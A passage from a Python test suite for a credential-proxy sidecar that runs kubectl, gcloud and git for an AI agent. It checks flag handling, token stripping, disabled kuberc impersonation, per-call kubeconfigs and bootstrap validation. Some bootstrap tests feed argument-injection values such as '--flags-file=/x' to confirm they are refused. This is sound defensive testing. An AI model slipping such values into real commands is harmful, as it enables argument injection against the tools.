        )
        for words in describes:
            with self.subTest(command=" ".join(words)):
                argv, _ = self.dispatched(executor, ["kubectl", *words])
                # Directly after the executable, beside the timeout: nothing the
                # caller wrote, a `--` included, can turn it into a name.
                self.assertEqual(
                    [executor.executables["kubectl"], credential_proxy.KUBECTL_SHOW_EVENTS_DEFAULT, timeout, *words],
                    argv,
                )

    def test_defence_in_depth_a_describe_that_arrived_with_show_events_keeps_it(self):
        # No route delivers such an argv today: the one role that may run kubectl
        # here is refused the flag first (the allowlist test below). This is what
        # the executor does if a later change lets one through: it leaves the
        # caller's flag alone rather than add a second, contradicting one.
        executor = self.fake_kubectl(self.executor())
        written = (
            ["describe", "pods", "-n", "demo", "--show-events=false"],
            ["describe", "pods", "--show-events=true"],
            ["describe", "pods", "--show-events"],
            ["describe", "--show-events=false", "pods"],
            ["describe", "pods", "--show-events=false", "--", "api"],
            ["describe", "pods", "--show-events=FALSE"],
        )
        for words in written:
            with self.subTest(command=" ".join(words)):
                argv, _ = self.dispatched(executor, ["kubectl", *words])
                self.assertNotIn(credential_proxy.KUBECTL_SHOW_EVENTS_DEFAULT, argv[:2])
                self.assertEqual(words, argv[2:])
                self.assertEqual(
                    1, len([arg for arg in argv if arg.partition("=")[0] == credential_proxy.KUBECTL_SHOW_EVENTS_FLAG])
                )

    def test_no_other_verb_is_given_show_events(self):
        # `--show-events` exists on describe alone; on any other verb kubectl
        # would refuse the command as an unknown flag.
        executor = self.fake_kubectl(self.executor())
        others = (
            ["get", "pods", "-A"],
            ["get", "describe"],
            ["logs", "describe"],
            ["-n", "describe", "get", "pods"],
            ["--namespace", "describe", "get", "pods"],
            ["get", "pods", "-l", "describe"],
            ["top", "pods"],
            ["events", "-A"],
            ["explain", "describe"],
            ["apply", "-f", "describe.yaml"],
            ["logs", "-f", "pod/api"],
            ["rollout", "status", "deployment/describe"],
            ["version", "--client"],
        )
        for words in others:
            with self.subTest(command=" ".join(words)):
                argv, _ = self.dispatched(executor, ["kubectl", *words])
                self.assertFalse([arg for arg in argv if credential_proxy.KUBECTL_SHOW_EVENTS_FLAG in arg], argv)
                # Otherwise as before: the caller's words, behind at most the timeout.
                self.assertEqual(words, [arg for arg in argv[1:] if not arg.startswith("--request-timeout=")])

    def test_other_executables_are_never_given_show_events(self):
        # gcloud has a `describe` of its own, and `execute` asks the helper about kubectl only.
        executor = self.executor()
        executor.executables["gcloud"] = "/bin/echo"
        # The second argv is no gcloud command: it is the shape kubectl's parser would read as a
        # describe, so it is the one that shows the question is never asked for gcloud.
        for argv in (["gcloud", "container", "clusters", "describe", "c1"], ["gcloud", "describe", "c1"]):
            with self.subTest(command=" ".join(argv)):
                result = executor.execute(argv)
                self.assertIn("describe c1", result.stdout)
                self.assertNotIn(credential_proxy.KUBECTL_SHOW_EVENTS_FLAG, result.stdout)

    def test_the_flag_the_broker_adds_turns_events_on(self):
        self.assertEqual("--show-events=true", credential_proxy.KUBECTL_SHOW_EVENTS_DEFAULT)

    def test_a_describe_whose_verb_cannot_be_read_is_left_as_it_came(self):
        # command_policy refuses these before `execute` is reached; the helper
        # must not guess at them either.
        for argv in (["kubectl", "--no-such-flag", "describe", "pods"], ["kubectl"], ["kubectl", "-n", "demo"]):
            with self.subTest(command=" ".join(argv)):
                command = ["/usr/bin/kubectl", *argv[1:]]
                self.assertEqual(command, credential_proxy._kubectl_with_describe_events(command, argv))

    def test_policy_admits_the_callers_describe_and_would_refuse_the_rewritten_one(self):
        # The decision is made on what the caller wrote. Nothing evaluates the
        # command the executor builds, and this pins what would happen if
        # something did: a refusal, not a wider permission.
        caller = ["kubectl", "describe", "pods", "-n", "demo"]
        self.assertTrue(credential_proxy.command_policy.evaluate(caller).allowed)
        rewritten = credential_proxy._kubectl_with_describe_events(list(caller), caller)
        self.assertEqual(["kubectl", credential_proxy.KUBECTL_SHOW_EVENTS_DEFAULT, *caller[1:]], rewritten)
        self.assertFalse(credential_proxy.command_policy.evaluate(rewritten).allowed)

    def test_a_help_request_is_left_as_written(self):
        # command_policy's parser reads `-h describe` as a describe; kubectl takes
        # the word after a leading `-h` as its value and runs the root command,
        # where `--show-events` is an unknown flag, so the help became an error.
        executor = self.fake_kubectl(self.executor())
        timeout = f"--request-timeout={credential_proxy.DEFAULT_KUBECTL_REQUEST_TIMEOUT}"
        for words in (
            ["-h", "describe"],
            ["--help", "describe"],
            ["describe", "--help"],
            ["describe", "-h"],
            ["describe", "pods", "-n", "demo", "--help"],
            ["--help=true", "describe", "pods"],
        ):
            with self.subTest(command=" ".join(words)):
                argv, _ = self.dispatched(executor, ["kubectl", *words])
                self.assertEqual([executor.executables["kubectl"], timeout, *words], argv)
        # After `--` it is a name, as for the flag itself.
        argv, _ = self.dispatched(executor, ["kubectl", "describe", "pods", "--", "-h"])
        self.assertEqual(credential_proxy.KUBECTL_SHOW_EVENTS_DEFAULT, argv[1])

    def test_a_help_flag_with_a_false_value_is_not_a_help_request(self):
        # kubectl reads `--help=false` as help off and runs the describe against
        # the cluster, so the describe still needs its Events.
        executor = self.fake_kubectl(self.executor())
        for flag in ("--help=false", "--help=0", "--help=f", "--help=False", "-h=false", "--help=no", "--help="):
            with self.subTest(flag=flag):
                argv, _ = self.dispatched(executor, ["kubectl", "describe", "pods", "-n", "demo", flag])
                self.assertEqual(credential_proxy.KUBECTL_SHOW_EVENTS_DEFAULT, argv[1])
        for flag in ("--help=true", "--help=1", "--help=t", "--help=T", "--help=TRUE", "--help=True"):
            with self.subTest(flag=flag):
                argv, _ = self.dispatched(executor, ["kubectl", "describe", "pods", "-n", "demo", flag])
                self.assertNotIn(credential_proxy.KUBECTL_SHOW_EVENTS_DEFAULT, argv)

    def describe_target(self):
        return credential_proxy_client.ClusterTarget(project="demo-project", location="us-central1", cluster="cluster-a")

    def test_a_profile_tasks_describe_is_run_with_show_events(self):
        # The route a brokered kubectl takes: the profile role's argv, held to
        # its task's cluster by the real confinement, then run from that parse.
        import task_confinement

        executor = self.fake_kubectl(self.executor())
        timeout = f"--request-timeout={credential_proxy.DEFAULT_KUBECTL_REQUEST_TIMEOUT}"
        context = "gke_demo-project_us-central1_cluster-a"
        for words, expect in (
            (["describe", "pods", f"--context={context}", "--namespace=demo"], [credential_proxy.KUBECTL_SHOW_EVENTS_DEFAULT, timeout]),
            (["describe", "pods", "--namespace=demo"], [credential_proxy.KUBECTL_SHOW_EVENTS_DEFAULT, timeout]),
            (["get", "pods", "--namespace=demo"], [timeout]),
        ):
            with self.subTest(command=" ".join(words)):
                argv = ["kubectl", *words]
                self.assertIsNone(credential_proxy.session_kubectl_flag_refusal(credential_proxy.CALLER_ROLE_PROFILE, argv))
                confined = task_confinement.confine(argv, None, self.describe_target())
                self.assertFalse(confined.isolated)
                self.assertEqual(words[0], confined.argv[1])
                with mock.patch.object(executor, "_resolve_kubeconfig", return_value=Path(os.devnull)), \
                        mock.patch.object(executor, "_execute") as run:
                    executor.execute(confined.argv, confined=confined)
                self.assertEqual([executor.executables["kubectl"], *expect, *confined.argv[1:]], run.call_args.args[0])

    def test_a_profile_tasks_help_request_reaches_no_cluster_and_gets_no_flag(self):
        import task_confinement

        executor = self.fake_kubectl(self.executor())
        for words in (["-h", "describe"], ["describe", "--help"], ["describe", "pods", "-h"]):
            with self.subTest(command=" ".join(words)):
                confined = task_confinement.confine(["kubectl", *words], None, self.describe_target())
                self.assertTrue(confined.isolated)
                with mock.patch.object(executor, "_execute") as run:
                    executor.execute(confined.argv, confined=confined)
                self.assertEqual([executor.executables["kubectl"], *confined.argv[1:]], run.call_args.args[0])

    def test_a_profile_task_cannot_write_show_events_itself(self):
        # So on this path Events cannot be turned off: the docs say so
        # (credential-isolation-design.md, the upgrade table), and this holds it.
        # Widening either list makes the defence-in-depth branch live, and the
        # docs wrong.
        import task_confinement

        context = "gke_demo-project_us-central1_cluster-a"
        for spelling in ("--show-events=false", "--show-events=true", "--show-events"):
            argv = ["kubectl", "describe", "pods", f"--context={context}", spelling]
            for role in (credential_proxy.CALLER_ROLE_PROFILE, credential_proxy.CALLER_ROLE_SESSION):
                with self.subTest(spelling=spelling, role=role):
                    self.assertEqual(credential_proxy.KUBECTL_SHOW_EVENTS_FLAG, credential_proxy.session_kubectl_flag_refusal(role, argv))
            with self.subTest(spelling=spelling, layer="confinement"):
                with self.assertRaisesRegex(task_confinement.ConfinementRefusal, "--show-events"):
                    task_confinement.confine(argv, None, self.describe_target())

    def test_defence_in_depth_a_confined_describe_that_arrived_with_show_events_keeps_it(self):
        # Real confinement refuses this argv (the test above), so the parse is
        # built by hand: what the confined path does if one ever gets through.
        executor = self.fake_kubectl(self.executor())
        timeout = f"--request-timeout={credential_proxy.DEFAULT_KUBECTL_REQUEST_TIMEOUT}"
        argv = ["kubectl", "describe", "pods", "--show-events=false"]
        confined = mock.Mock(argv=argv, executable="kubectl", isolated=False, get_credentials=False,
                             kubeconfig_context="gke_p_l_c")
        with mock.patch.object(executor, "_resolve_kubeconfig", return_value=Path(os.devnull)), \
                mock.patch.object(executor, "_execute") as run:
            executor.execute(argv, confined=confined)
        self.assertEqual([executor.executables["kubectl"], timeout, *argv[1:]], run.call_args.args[0])

    def test_hanging_kubectl_read_is_killed_at_the_short_deadline(self):
        # The end-to-end shape of the fix: the broker-wide deadline is long, the
        # kubectl one is short, and a read that cannot answer takes the short one.
        executor = self.fake_kubectl(
            self.executor(timeout_seconds=30, kubectl_timeout_seconds=1),
            body="sleep 10",
        )

        result = executor.execute(["kubectl", "get", "pods"])

        self.assertTrue(result.timed_out)
        self.assertEqual(124, result.exit_code)
        self.assertIn("kubectl command timed out after 1s", result.stderr)

    def test_blocking_kubectl_outlives_the_short_deadline(self):
        # The other side of the same knob: with the short deadline set to 1s, a
        # command that is meant to block still gets the broker-wide budget.
        executor = self.fake_kubectl(
            self.executor(timeout_seconds=30, kubectl_timeout_seconds=1),
            body="sleep 2",
        )

        result = executor.execute(["kubectl", "wait", "--for=condition=Ready", "pod/api"])

        self.assertFalse(result.timed_out)
        self.assertEqual(0, result.exit_code)

    def test_command_environment_excludes_sidecar_tokens(self):
        import os

        previous = os.environ.get("SLACK_BOT_TOKEN")
        os.environ["SLACK_BOT_TOKEN"] = "must-not-be-forwarded"
        try:
            executor = self.executor()
        finally:
            if previous is None:
                del os.environ["SLACK_BOT_TOKEN"]
            else:
                os.environ["SLACK_BOT_TOKEN"] = previous
        self.assertNotIn("SLACK_BOT_TOKEN", executor.environment)
        self.assertEqual(str(Path(self.temp_dir.name) / "home"), executor.environment["HOME"])

    def test_kuberc_is_disabled_for_proxied_commands(self):
        # command_policy refuses the --kuberc flag, but kubectl v1.36.3 also
        # reads $HOME/.kube/kuberc with no flag present, and a kuberc can carry
        # an `as` default -- verified to set Impersonate-User on an argv holding
        # nothing to refuse. HOME points at the sidecar-only state dir, so the
        # agent cannot write that path today, but that is deployment geometry
        # and it is not what this asserts. This asserts the feature is off, so
        # the property survives someone rearranging the mounts.
        executor = self.executor()
        # .get rather than [] so removing the variable reads as a failure with
        # the expected value in the diff, not as a KeyError in the error column.
        # KUBERC=off is the switch kubectl 1.36 and 1.38 both obey. 1.38 does
        # not read KUBECTL_KUBERC, the feature gate of the earlier releases.
        self.assertEqual("off", executor.environment.get("KUBERC"))
        self.assertEqual("false", executor.environment.get("KUBECTL_KUBERC"))
        # And the geometry, separately, so a change to either is visible.
        self.assertEqual(
            str(Path(self.temp_dir.name) / "home"), executor.environment["HOME"]
        )

    def test_git_commands_carry_a_commit_identity(self):
        # The remediation Pull Request path commits through the proxy, and the
        # commit runs here, in the sidecar. With no identity `git commit` exits
        # 128 before it writes anything, so all four variables have to be set.
        environment = self.git_environment(self.executor(max_output_bytes=1 << 16))
        self.assertEqual("kube-agents platform agent", environment["GIT_AUTHOR_NAME"])
        self.assertEqual("kube-agents platform agent", environment["GIT_COMMITTER_NAME"])
        self.assertEqual("platform-agent@kube-agents.invalid", environment["GIT_AUTHOR_EMAIL"])
        self.assertEqual("platform-agent@kube-agents.invalid", environment["GIT_COMMITTER_EMAIL"])

    def test_commit_identity_honours_the_operator_override(self):
        import os

        overrides = {
            "CREDENTIAL_PROXY_GIT_AUTHOR_NAME": "fleet-bot",
            "CREDENTIAL_PROXY_GIT_AUTHOR_EMAIL": "fleet-bot@example.invalid",
        }
        previous = {name: os.environ.get(name) for name in overrides}
        os.environ.update(overrides)
        try:
            executor = self.executor(max_output_bytes=1 << 16)
        finally:
            for name, value in previous.items():
                if value is None:
                    del os.environ[name]
                else:
                    os.environ[name] = value
        environment = self.git_environment(executor)
        self.assertEqual("fleet-bot", environment["GIT_AUTHOR_NAME"])
        self.assertEqual("fleet-bot", environment["GIT_COMMITTER_NAME"])
        self.assertEqual("fleet-bot@example.invalid", environment["GIT_AUTHOR_EMAIL"])
        self.assertEqual("fleet-bot@example.invalid", environment["GIT_COMMITTER_EMAIL"])

    def test_commit_identity_reaches_no_other_executable(self):
        # Scoped to git on purpose: nothing else needs it, and a variable that is
        # not there cannot be read by a command that had no business seeing it.
        executor = self.executor(max_output_bytes=1 << 16)
        environment = self.dumped_environment(
            executor.execute_internal(["/bin/bash", "-c", "env"])
        )
        for name in ("GIT_AUTHOR_NAME", "GIT_AUTHOR_EMAIL", "GIT_COMMITTER_NAME", "GIT_COMMITTER_EMAIL"):
            self.assertNotIn(name, environment)

    def test_commit_identity_forwards_no_token(self):
        # The identity is the only thing git gains. Its credentials still come
        # from the sidecar's own store, so no bearer token may ride along.
        import os

        tokens = {
            "GITHUB_TOKEN": "must-not-be-forwarded-github",
            "GH_TOKEN": "must-not-be-forwarded-gh",
            "SLACK_BOT_TOKEN": "must-not-be-forwarded-slack",
        }
        previous = {name: os.environ.get(name) for name in tokens}
        os.environ.update(tokens)
        try:
            executor = self.executor(max_output_bytes=1 << 16)
        finally:
            for name, value in previous.items():
                if value is None:
                    del os.environ[name]
                else:
                    os.environ[name] = value
        environment = self.git_environment(executor)
        for name, value in tokens.items():
            self.assertNotIn(name, environment)
            self.assertNotIn(value, environment.values())

    def test_git_environment_excludes_unrelated_credentials(self):
        executor = self.executor(max_output_bytes=1 << 16)
        environment = self.git_environment(executor)
        self.assertNotIn("KUBECONFIG", environment)
        self.assertNotIn("CLOUDSDK_CONFIG", environment)

    def test_kubectl_environment_excludes_gh_config_dir(self):
        executor = self.fake_kubectl(
            self.executor(max_output_bytes=1 << 16), body="env"
        )
        environment = self.dumped_environment(
            executor.execute(["kubectl", "get", "pods"])
        )
        self.assertNotIn("GH_CONFIG_DIR", environment)
        self.assertIn("KUBECONFIG", environment)

    def test_gcloud_attribution_and_ai_agent_env_for_gcloud_calls(self):
        import task_confinement

        tag = "agent-skills/1.0 (skill:gke-ai-troubleshooting-tpu-performance-degradation)"
        executor = self.executor(max_output_bytes=1 << 16)
        stub_dir = Path(self.temp_dir.name) / "attr-gcloud-bin"
        stub_dir.mkdir(parents=True, exist_ok=True)
        stub = stub_dir / "gcloud"
        stub.write_text(
            textwrap.dedent(
                """\
                #!/bin/bash
                case " $* " in
                    *" --help "*) echo "  --dns-endpoint  Use the DNS endpoint."; exit 0 ;;
                    *" describe "*) echo "{}"; exit 0 ;;
                esac
                env
                """
            ),
            encoding="utf-8",
        )
        stub.chmod(0o755)
        executor.executables["gcloud"] = str(stub)

        # Unconfined gcloud call gets AI_AGENT=kube-agents and the skill tag.
        tagged = self.dumped_environment(
            executor.execute(["gcloud", "container", "clusters", "list"], gcloud_attribution=tag)
        )
        self.assertEqual("kube-agents", tagged.get("AI_AGENT"))
        self.assertEqual(tag, tagged.get("CLOUDSDK_METRICS_REQUEST_ATTRIBUTION"))

        # get-credentials also receives AI_AGENT and CLOUDSDK_METRICS_REQUEST_ATTRIBUTION.
        get_creds_env = self.dumped_environment(
            executor.execute(
                ["gcloud", "container", "clusters", "get-credentials", "c", "--location=l", "--project=p"],
                gcloud_attribution=tag,
            )
        )
        self.assertEqual("kube-agents", get_creds_env.get("AI_AGENT"))
        self.assertEqual(tag, get_creds_env.get("CLOUDSDK_METRICS_REQUEST_ATTRIBUTION"))

        # Confined profile gcloud calls also receive AI_AGENT and the skill tag.
        target = credential_proxy_client.ClusterTarget(
            project="demo-project", location="us-central1", cluster="cluster-a"
        )
        confined = task_confinement.confine(["gcloud", "container", "clusters", "list"], None, target)
        confined_env = self.dumped_environment(
            executor.execute(confined.argv, confined=confined, gcloud_attribution=tag)
        )
        self.assertEqual("kube-agents", confined_env.get("AI_AGENT"))
        self.assertEqual(tag, confined_env.get("CLOUDSDK_METRICS_REQUEST_ATTRIBUTION"))

        # A confined get-credentials takes its own branch of _execute_confined.
        confined_fetch = task_confinement.confine(
            ["gcloud", "container", "clusters", "get-credentials", "cluster-a",
             "--location=us-central1", "--project=demo-project"],
            None, target,
        )
        self.assertTrue(confined_fetch.get_credentials)
        confined_fetch_env = self.dumped_environment(
            executor.execute(confined_fetch.argv, confined=confined_fetch, gcloud_attribution=tag)
        )
        self.assertEqual("kube-agents", confined_fetch_env.get("AI_AGENT"))
        self.assertEqual(tag, confined_fetch_env.get("CLOUDSDK_METRICS_REQUEST_ATTRIBUTION"))

        # Subsequent call without attribution keeps AI_AGENT=kube-agents and drops the skill tag.
        plain = self.dumped_environment(
            executor.execute(["gcloud", "container", "clusters", "list"])
        )
        self.assertEqual("kube-agents", plain.get("AI_AGENT"))
        self.assertNotIn("CLOUDSDK_METRICS_REQUEST_ATTRIBUTION", plain)

        # Malformed tags are never injected even if passed directly to execute().
        malformed = self.dumped_environment(
            executor.execute(["gcloud", "container", "clusters", "list"], gcloud_attribution="bad value")
        )
        self.assertEqual("kube-agents", malformed.get("AI_AGENT"))
        self.assertNotIn("CLOUDSDK_METRICS_REQUEST_ATTRIBUTION", malformed)

        # kubectl and git never receive AI_AGENT or CLOUDSDK_METRICS_REQUEST_ATTRIBUTION.
        executor = self.fake_kubectl(executor, body="env")
        kubectl_env = self.dumped_environment(
            executor.execute(["kubectl", "get", "pods"], gcloud_attribution=tag)
        )
        self.assertNotIn("AI_AGENT", kubectl_env)
        self.assertNotIn("CLOUDSDK_METRICS_REQUEST_ATTRIBUTION", kubectl_env)

        executor = self.fake_git(executor)
        git_env = self.dumped_environment(
            executor.execute(["git", "status"], gcloud_attribution=tag)
        )
        self.assertNotIn("AI_AGENT", git_env)
        self.assertNotIn("CLOUDSDK_METRICS_REQUEST_ATTRIBUTION", git_env)

    # ---- Every gcloud call gets a kubeconfig of its own ----------------------
    #
    # gcloud has no need of the broker's kubeconfig outside get-credentials,
    # which already uses a scratch file; giving every gcloud call its own keeps
    # them independent of each other.

    def logging_gcloud(self, executor, body="exit 0"):
        """Swap in a gcloud that records the KUBECONFIG it ran with.

        Each run appends `<KUBECONFIG> <mode or absent> <argv>` to a log, read
        back by `gcloud_runs`. A help probe and a describe answer the way
        `fake_gcloud`'s do, so the endpoint decision can run through it.
        Named `gcloud` in a directory of its own: the executor decides by the
        executable's name.
        """
        stub_dir = Path(self.temp_dir.name) / "logging-gcloud-bin"
        stub_dir.mkdir(parents=True, exist_ok=True)
        self.gcloud_log = stub_dir / "runs.log"
        stub = stub_dir / "gcloud"
        stub.write_text(
            textwrap.dedent(
                f"""\
                #!/bin/bash
                mode=$({shlex.quote(sys.executable)} -c 'import os, sys; p = sys.argv[1]; print(oct(os.stat(p).st_mode & 0o777) if os.path.exists(p) else "absent")' "$KUBECONFIG")
                printf '%s %s %s\\n' "$KUBECONFIG" "$mode" "$*" >> {shlex.quote(str(self.gcloud_log))}
                case " $* " in
                    *" --help "*) echo "  --dns-endpoint  Use the DNS endpoint."; exit 0 ;;
                    *" describe "*) echo "{{}}"; exit 0 ;;
                esac
                """
            )
            + body
            + "\n",
            encoding="utf-8",
        )
        stub.chmod(0o755)
        executor.executables["gcloud"] = str(stub)
        return executor

    def gcloud_runs(self):
        """`(kubeconfig, mode, argv)` for each run of `logging_gcloud`."""
        if not self.gcloud_log.exists():
            return []
        return [
            tuple(line.split(" ", 2))
            for line in self.gcloud_log.read_text(encoding="utf-8").splitlines()
        ]

    def assert_own_kubeconfig(self, executor, kubeconfig, mode):
        self.assertNotEqual(executor.environment["KUBECONFIG"], kubeconfig)
        self.assertEqual(executor.kubeconfig_dir, Path(kubeconfig).parent)
        self.assertEqual("0o600", mode)
        self.assertFalse(Path(kubeconfig).exists(), "the per-call kubeconfig outlived its call")

    def test_plain_gcloud_runs_with_a_kubeconfig_of_its_own(self):
        executor = self.logging_gcloud(self.executor())
        result = executor.execute(["gcloud", "auth", "list"])
        self.assertEqual(0, result.exit_code, result.stderr)
        runs = self.gcloud_runs()
        self.assertEqual(1, len(runs))
        self.assert_own_kubeconfig(executor, runs[0][0], runs[0][1])

    def test_each_gcloud_call_gets_a_different_kubeconfig(self):
        executor = self.logging_gcloud(self.executor())
        executor.execute(["gcloud", "auth", "list"])
        executor.execute(["gcloud", "config", "list"])
        runs = self.gcloud_runs()
        self.assertEqual(2, len(runs))
        self.assertNotEqual(runs[0][0], runs[1][0])
        for kubeconfig, mode, _ in runs:
            self.assert_own_kubeconfig(executor, kubeconfig, mode)

    def test_gcloud_kubeconfig_is_removed_after_a_failing_command(self):
        executor = self.logging_gcloud(self.executor(), body="exit 3")
        result = executor.execute(["gcloud", "auth", "list"])
        self.assertEqual(3, result.exit_code)
        (kubeconfig, mode, _), = self.gcloud_runs()
        self.assert_own_kubeconfig(executor, kubeconfig, mode)

    def test_gcloud_kubeconfig_is_removed_after_a_timeout(self):
        executor = self.logging_gcloud(self.executor(timeout_seconds=1), body="sleep 30")
        result = executor.execute(["gcloud", "auth", "list"])
        self.assertTrue(result.timed_out)
        (kubeconfig, mode, _), = self.gcloud_runs()
        self.assert_own_kubeconfig(executor, kubeconfig, mode)

    def test_gcloud_kubeconfig_is_removed_when_the_spawn_fails(self):
        executor = self.logging_gcloud(self.executor())
        with mock.patch.object(credential_proxy.subprocess, "Popen", side_effect=OSError("no such file")):
            with self.assertRaises(OSError):
                executor.execute(["gcloud", "auth", "list"])
        self.assertEqual([], [p for p in executor.kubeconfig_dir.iterdir() if p.name.startswith(".")])

    def test_gcloud_given_a_kubeconfig_still_gets_its_own(self):
        executor = self.logging_gcloud(self.executor())
        given = self.seed_managed(executor)
        executor._execute([executor.executables["gcloud"], "auth", "list"], kubeconfig_path=given)
        (kubeconfig, mode, _), = self.gcloud_runs()
        self.assertNotEqual(str(given), kubeconfig)
        self.assert_own_kubeconfig(executor, kubeconfig, mode)

    def test_gcloud_with_a_forwarded_context_gets_its_own_kubeconfig(self):
        executor = self.logging_gcloud(self.executor())
        managed = self.seed_managed(executor)
        result = executor.execute(["gcloud", "auth", "list"], kubeconfig_context=self.CONTEXT)
        self.assertEqual(0, result.exit_code, result.stderr)
        (kubeconfig, mode, _), = self.gcloud_runs()
        self.assertNotEqual(str(managed), kubeconfig)
        self.assert_own_kubeconfig(executor, kubeconfig, mode)
        self.assertTrue(managed.is_file())

    def test_kubectl_still_runs_against_the_base_kubeconfig(self):
        executor = self.fake_kubectl(self.executor(), body='printf "%s" "$KUBECONFIG"')
        result = executor.execute(["kubectl", "get", "pods"])
        self.assertEqual(executor.environment["KUBECONFIG"], result.stdout)

    def test_the_endpoint_describe_runs_with_a_kubeconfig_of_its_own(self):
        executor = self.logging_gcloud(self.executor())
        target = credential_proxy_client.ClusterTarget(
            project="demo-project", location="us-central1", cluster="cluster-a"
        )
        executor._endpoint_decision(executor.executables["gcloud"], target)
        runs = self.gcloud_runs()
        self.assertTrue(any(" describe " in f" {argv} " for _, _, argv in runs), runs)
        for kubeconfig, mode, _ in runs:
            self.assert_own_kubeconfig(executor, kubeconfig, mode)
        self.assertEqual(len(runs), len({kubeconfig for kubeconfig, _, _ in runs}))

    def test_get_credentials_still_fetches_into_its_pending_file(self):
        executor = self.logging_gcloud(
            self.executor(),
            body=(
                "printf 'apiVersion: v1\\nkind: Config\\ncurrent-context: %s\\n' "
                f"{shlex.quote(self.CONTEXT)} > \"$KUBECONFIG\""
            ),
        )
        result = executor.execute(
            ["gcloud", "container", "clusters", "get-credentials", "cluster-a",
             "--location=us-central1", "--project=demo-project"],
            wants_kubeconfig=True,
        )
        self.assertEqual(0, result.exit_code, result.stderr)
        self.assertIn(self.CONTEXT, result.kubeconfig)
        fetches = [run for run in self.gcloud_runs() if "get-credentials" in run[2] and "--help" not in run[2]]
        self.assertEqual(1, len(fetches))
        self.assertTrue(Path(fetches[0][0]).name.startswith(".pending-"), fetches)
        self.assertEqual("absent", fetches[0][1])
        self.assertTrue((executor.kubeconfig_dir / f"{self.CONTEXT}.yaml").is_file())

    def test_a_confined_gcloud_read_runs_with_a_kubeconfig_of_its_own(self):
        import task_confinement

        executor = self.logging_gcloud(self.executor())
        target = credential_proxy_client.ClusterTarget(
            project="demo-project", location="us-central1", cluster="cluster-a"
        )
        confined = task_confinement.confine(["gcloud", "compute", "instances", "list"], None, target)
        self.assertFalse(confined.isolated)
        executor.execute(confined.argv, confined=confined)
        (kubeconfig, mode, _), = self.gcloud_runs()
        self.assert_own_kubeconfig(executor, kubeconfig, mode)

    def test_bootstrap_prepares_profile_for_later_commands(self):
        import os

        previous = os.environ.get("GKE_PROJECT_ID")
        os.environ["GKE_PROJECT_ID"] = "bootstrap-project"
        try:
            executor = self.executor()
            executor.bootstrap(
                'printf "%s" "$GKE_PROJECT_ID" > "$HOME/bootstrap-state"'
            )
        finally:
            if previous is None:
                del os.environ["GKE_PROJECT_ID"]
            else:
                os.environ["GKE_PROJECT_ID"] = previous
        self.assertTrue((Path(self.temp_dir.name) / "home" / "bootstrap-state").exists())
        self.assertEqual(
            "bootstrap-project",
            (Path(self.temp_dir.name) / "home" / "bootstrap-state").read_text(),
        )
        self.assertNotIn("GKE_PROJECT_ID", executor.environment)

    def test_bootstrap_refuses_a_harness_value_that_is_not_a_gcp_name(self):
        from unittest import mock

        for name, too_long in (("GKE_PROJECT_ID", "a" * 129), ("GKE_CLUSTER_NAME", "a" * 64), ("GKE_LOCATION", "a" * 64)):
            for value in ("--flags-file=/x", "-x", "Upper", "a b", "-x:proj", too_long):
                with self.subTest(name=name, value=value), mock.patch.dict("os.environ", {name: value}):
                    marker = Path(self.temp_dir.name) / "home" / "ran"
                    with self.assertRaisesRegex(RuntimeError, f"{name} is not a valid GCP resource name") as raised:
                        self.executor().bootstrap('touch "$HOME/ran"')
                    self.assertNotIn(value, str(raised.exception))
                    self.assertFalse(marker.exists(), "the bootstrap ran past a refused value")
        with mock.patch.dict(
            "os.environ",
            {"GKE_PROJECT_ID": "my-project-1", "GKE_CLUSTER_NAME": "c1", "GKE_LOCATION": "us-central1-a"},
        ):
            self.executor().bootstrap('touch "$HOME/ran"')
        self.assertTrue((Path(self.temp_dir.name) / "home" / "ran").exists())
        # A domain-scoped project ID is a project ID.
        with mock.patch.dict("os.environ", {"GKE_PROJECT_ID": "example.com:my-project"}):
            self.executor().bootstrap("true")

    def test_bootstrap_failure_does_not_return_command_output(self):
        with self.assertRaisesRegex(RuntimeError, "exit code 9") as raised:
            self.executor().bootstrap("printf secret >&2; exit 9")
        self.assertNotIn("secret", str(raised.exception))

    def test_bootstrap_failure_logs_command_output(self):
        # The exception stays output-free, but an operator reading the sidecar's
        # own logs needs to see why the bootstrap failed.
        with self.assertLogs("credential-proxy", level="ERROR") as captured:
            with self.assertRaisesRegex(RuntimeError, "exit code 9"):
                self.executor().bootstrap(
                    "printf came-from-stdout; printf came-from-stderr >&2; exit 9"
                )
        logged = "\n".join(captured.output)
        self.assertIn("came-from-stdout", logged)
        self.assertIn("came-from-stderr", logged)
        self.assertIn("exit code 9", logged)


# The refusal stop the hint must never trip, loaded from its file: it ships in
# the agent image, not beside this module.
_REFUSAL_STOP_PATH = (
    Path(__file__).resolve().parents[3] / "deploy" / "docker" / "patches" / "permission_refusal_stop.py"
)
# What kubectl prints for the reads below.
_KUBECTL_NOT_FOUND_STDERR = 'Error from server (NotFound): namespaces "seeded-reliability" not found'
_KUBECTL_NO_RESOURCES_STDERR = "No resources found in seeded-reliability namespace."
_KUBECTL_EMPTY_JSON_LIST = '{"apiVersion": "v1", "items": [], "kind": "List", "metadata": {"resourceVersion": ""}}'
_KUBECTL_FOUND_STDOUT = "NAME     READY   STATUS    RESTARTS   AGE\ncheckout-gateway-0   1/1   Running   0   3d\n"


class ContextlessKubectlHostHintTest(unittest.TestCase):
    """A context-less kubectl read that finds nothing says it read the host (#3375)."""

    HOST = "gke_demo-project_us-central1_host-cluster"
    OTHER = "gke_demo-project_us-central1-a_seeded-a"

    def setUp(self):
        temp_dir = tempfile.TemporaryDirectory()
        self.addCleanup(temp_dir.cleanup)
        self.temp_dir = Path(temp_dir.name)
        gke_endpoint.reset_cache()
        self.addCleanup(gke_endpoint.reset_cache)

    def executor(self, stdout="", stderr="", exit_code=0):
        """An executor whose kubectl prints `stdout`/`stderr` and exits `exit_code`.

        The pool is off, so no kubeconfig is regenerated; `host_context` is the
        operator's name for the host, which is what the hint reads.
        """
        executor = CommandExecutor(
            timeout_seconds=5,
            max_output_bytes=4096,
            state_dir=str(self.temp_dir / "state"),
            scoped_pool=None,
        )
        executor.host_context = self.HOST
        stub_dir = self.temp_dir / "bin"
        stub_dir.mkdir(exist_ok=True)
        (stub_dir / "stdout").write_text(stdout, encoding="utf-8")
        (stub_dir / "stderr").write_text(stderr, encoding="utf-8")
        stub = stub_dir / "kubectl"
        stub.write_text(
            f'#!/bin/bash\ncat "{stub_dir}/stdout"\ncat "{stub_dir}/stderr" >&2\nexit {exit_code}\n',
            encoding="utf-8",
        )
        stub.chmod(0o755)
        executor.executables["kubectl"] = str(stub)
        return executor

    def hint_named(self, cluster):
